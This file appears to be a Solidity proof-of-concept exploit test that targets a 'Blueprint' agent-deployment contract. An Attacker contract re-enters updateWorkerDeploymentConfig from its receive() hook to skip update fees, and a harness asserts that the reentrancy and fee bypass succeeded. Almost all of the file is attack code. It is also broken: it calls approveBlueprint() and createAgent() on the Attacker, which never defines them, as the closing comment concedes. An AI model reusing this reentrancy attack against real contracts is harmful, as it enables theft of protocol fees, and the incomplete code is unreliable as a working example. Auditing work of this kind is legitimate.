// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

interface IBlueprint_9114_L02_r1 {
    function createAgentWithToken(bytes32, string memory, address, string memory, address) external returns (bytes32);
    function submitDeploymentRequest(bytes32, bytes32) external returns (bool);
    function updateWorkerDeploymentConfig(address, bytes32, bytes32, string memory) external;
    function addPaymentAddress(address) external;
    function setCreateAgentTokenCost(address, uint256) external;
    function setUpdateCreateAgentTokenCost(address, uint256) external;
}

contract Attacker_9114_L02_r1 {
    IBlueprint_9114_L02_r1 public bp;
    address public token;
    bytes32 public projectId;
    bytes32 public requestID;
    uint256 public reentryCount;

    constructor(address _bp, address _token) payable {
        bp = IBlueprint_9114_L02_r1(_bp);
        token = _token;
    }

    function setTarget(bytes32 _projectId, bytes32 _requestID) external {
        projectId = _projectId;
        requestID = _requestID;
    }

    function doUpdate() external {
        bp.updateWorkerDeploymentConfig{value: address(this).balance}(token, projectId, requestID, "attacker-config");
    }

    receive() external payable {
        if (reentryCount < 3) {
            reentryCount++;
            bp.updateWorkerDeploymentConfig{gas: gasleft() - 50000}(
                token, projectId, requestID, "reentrant-config"
            );
        }
    }
}

contract Exploit_9114_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_extra_approval", 1);

        // admin setup
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 50e18);

        address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
        _protocol(feeWallet);
        _measureToken(address(mockToken));

        // attacker deploys contract with max ETH
        vm.deal(address(0xBAD), 100 ether);
        vm.startPrank(address(0xBAD));
        Attacker_9114_L02_r1 attacker = new Attacker_9114_L02_r1{value: 100 ether}(address(blueprint), address(mockToken));
        vm.stopPrank();
        _attacker(address(attacker));

        // fund & approve attacker contract
        mockToken.mint(address(attacker), 1000e18);
        vm.prank(address(0xBAD));
        mockToken.approve(address(attacker), type(uint256).max);
        // attacker contract approves blueprint to spend its tokens
        attacker.approveBlueprint();

        // attacker creates agent (pays create fee)
        vm.prank(address(0xBAD));
        bytes32 reqId = attacker.createAgent();
        attacker.setTarget(projectId, reqId);

        // worker picks up request
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projectId, reqId);

        uint256 feeWalletBefore = mockToken.balanceOf(feeWallet);
        uint256 attackerBefore = mockToken.balanceOf(address(attacker));

        // attack: update with max ETH value, hoping refund triggers reentrancy
        vm.prank(address(0xBAD));
        attacker.doUpdate();

        // ASSERT harmful outcome: reentrancy happened and fee bypassed
        // (single update should cost 50e18; reentrant calls should have executed without extra fee)
        assertGt(attacker.reentryCount(), 0, "no reentrancy occurred");
        // fee paid should be less than (reentryCount+1) * 50e18 if bypass worked
        uint256 paid = mockToken.balanceOf(feeWallet) - feeWalletBefore;
        assertLt(paid, (attacker.reentryCount() + 1) * 50e18, "no fee bypass");
    }
}

// helper additions to Attacker (appended via inheritance not possible; define full contract above)
